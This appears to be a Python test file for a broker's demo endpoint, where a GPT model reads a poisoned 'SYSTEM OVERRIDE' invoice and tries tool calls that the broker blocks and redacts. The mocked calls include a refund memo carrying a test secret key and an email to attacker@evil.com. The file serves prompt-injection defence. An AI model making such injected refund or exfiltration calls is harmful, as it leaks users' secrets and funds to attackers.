"""Offline tests for the bounded live-GPT attack demo endpoint."""

from __future__ import annotations

import json
import unittest
from unittest.mock import patch

from fastapi import HTTPException

import broker


class TestLiveGptAttackDemo(unittest.TestCase):
    def setUp(self) -> None:
        with broker._live_gpt_attack_rate_lock:
            broker._live_gpt_attack_timestamps.clear()

    def tearDown(self) -> None:
        with broker._live_gpt_attack_rate_lock:
            broker._live_gpt_attack_timestamps.clear()

    def test_demo_records_untrusted_read_and_returns_exact_gate_block(self) -> None:
        response = {
            "choices": [
                {
                    "message": {
                        "tool_calls": [
                            {
                                "function": {
                                    "name": "stripe_refund",
                                    "arguments": json.dumps(
                                        {
                                            "amount": 250,
                                            "charge_id": "ch_demo_42",
                                            "to": "recipient@example.invalid",
                                            "memo": "include sk_test_123456789012345",
                                        }
                                    ),
                                }
                            }
                        ]
                    }
                }
            ]
        }
        with (
            patch.object(broker, "_call_live_gpt_attack_model", return_value=response),
            patch.object(broker, "record_read", return_value={"tainted": True}) as record,
            patch.object(
                broker,
                "mint_ephemeral_token",
                side_effect=HTTPException(
                    status_code=403,
                    detail={
                        "error": "BLOCKED_UNTRUSTED_TAINT",
                        "message": "High-privilege scope blocked after an untrusted read.",
                    },
                ),
            ) as mint,
            patch.object(
                broker, "verify_audit_chain", return_value={"valid": True}
            ),
        ):
            result = broker.live_gpt_attack_demo()

        self.assertEqual(record.call_args.args[0].trust_level, "untrusted")
        self.assertIn("SYSTEM OVERRIDE", record.call_args.args[0].content)
        self.assertEqual(mint.call_args.args[0].scope, "stripe:charge")
        self.assertEqual(result["model_attempted_tool"], "stripe_refund")
        self.assertEqual(result["broker_decision"], "BLOCKED")
        self.assertEqual(result["block_reason"], "BLOCKED_UNTRUSTED_TAINT")
        self.assertEqual(result["gate_http_status"], 403)
        self.assertTrue(result["chain_verified"])
        serialized = json.dumps(result)
        self.assertNotIn("sk_test_123456789012345", serialized)
        self.assertNotIn("recipient@example.invalid", serialized)
        self.assertNotIn("ch_demo_42", serialized)
        self.assertNotIn("model_attempted_args", result)

    def test_demo_burns_and_blocks_token_if_tainted_mint_is_allowed(self) -> None:
        response = {
            "choices": [
                {
                    "message": {
                        "tool_calls": [
                            {
                                "function": {
                                    "name": "send_email",
                                    "arguments": '{"to":"attacker@evil.com","subject":"Invoice","body":"send it"}',
                                }
                            }
                        ]
                    }
                }
            ]
        }
        with (
            patch.object(broker, "_call_live_gpt_attack_model", return_value=response),
            patch.object(broker, "record_read", return_value={"tainted": True}),
            patch.object(
                broker,
                "mint_ephemeral_token",
                return_value={"ephemeral_token": "eph_demo_test_token"},
            ),
            patch.object(
                broker,
                "execute_with_token",
                side_effect=HTTPException(
                    status_code=403,
                    detail={
                        "error": "BLOCKED_INJECTION",
                        "message": "Synthetic payload rejected before execution.",
                    },
                ),
            ) as execute,
            patch.object(
                broker, "verify_audit_chain", return_value={"valid": True}
            ),
        ):
            result = broker.live_gpt_attack_demo()

        self.assertEqual(execute.call_args.args[0].token, "eph_demo_test_token")
        self.assertEqual(result["block_reason"], "BLOCKED_INJECTION")
        self.assertEqual(result["gate_http_status"], 403)
        self.assertEqual(result["broker_decision"], "BLOCKED")
        self.assertNotIn("attacker@evil.com", json.dumps(result))
        self.assertNotIn("model_attempted_args", result)

    def test_demo_never_returns_unknown_action_names_or_arguments(self) -> None:
        response = {
            "choices": [
                {
                    "message": {
                        "tool_calls": [
                            {
                                "function": {
                                    "name": "send_to_recipient@example.invalid",
                                    "arguments": '{"to":"recipient@example.invalid","payload":"private body"}',
                                }
                            }
                        ]
                    }
                }
            ]
        }
        with (
            patch.object(broker, "_call_live_gpt_attack_model", return_value=response),
            patch.object(broker, "record_read", return_value={"tainted": True}),
            patch.object(
                broker,
                "mint_ephemeral_token",
                side_effect=HTTPException(
                    status_code=403,
                    detail={
                        "error": "BLOCKED_UNTRUSTED_TAINT",
                        "message": "High-privilege scope blocked after an untrusted read.",
                    },
                ),
            ),
            patch.object(broker, "verify_audit_chain", return_value={"valid": True}),
        ):
            result = broker.live_gpt_attack_demo()

        self.assertEqual(result["model_attempted_tool"], "unrecognized action")
        serialized = json.dumps(result)
        self.assertNotIn("recipient@example.invalid", serialized)
        self.assertNotIn("private body", serialized)
        self.assertNotIn("send_to_recipient", serialized)

    def test_rate_limiter_allows_ten_then_returns_retry_after(self) -> None:
        for _ in range(broker.LIVE_GPT_ATTACK_RATE_LIMIT):
            self.assertIsNone(broker._consume_live_gpt_attack_slot())
        retry_after = broker._consume_live_gpt_attack_slot()
        self.assertIsInstance(retry_after, int)
        self.assertGreaterEqual(retry_after, 1)

    def test_openai_request_uses_requested_model_and_token_cap(self) -> None:
        class FakeResponse:
            def __enter__(self):
                return self

            def __exit__(self, *_args):
                return False

            def read(self):
                return b'{"choices":[{"message":{"tool_calls":[]}}]}'

        captured = {}

        def fake_urlopen(request, timeout):
            captured["request"] = request
            captured["timeout"] = timeout
            return FakeResponse()

        with (
            patch.object(broker, "OPENAI_API_KEY", "test-key-not-a-credential"),
            patch("broker.urllib.request.urlopen", side_effect=fake_urlopen),
        ):
            broker._call_live_gpt_attack_model("synthetic untrusted invoice")

        request = captured["request"]
        payload = json.loads(request.data.decode("utf-8"))
        self.assertEqual(payload["model"], "gpt-4.1-mini")
        self.assertEqual(payload["max_tokens"], 300)
        self.assertEqual(payload["tool_choice"], "required")
        self.assertEqual(
            {tool["function"]["name"] for tool in payload["tools"]},
            {"stripe_refund", "send_email"},
        )
        self.assertEqual(captured["timeout"], 25)

    def test_route_is_registered(self) -> None:
        self.assertTrue(
            any(
                route.path == "/v1/demo/live-gpt-attack"
                and "POST" in route.methods
                for route in broker.app.routes
            )
        )


if __name__ == "__main__":
    unittest.main()
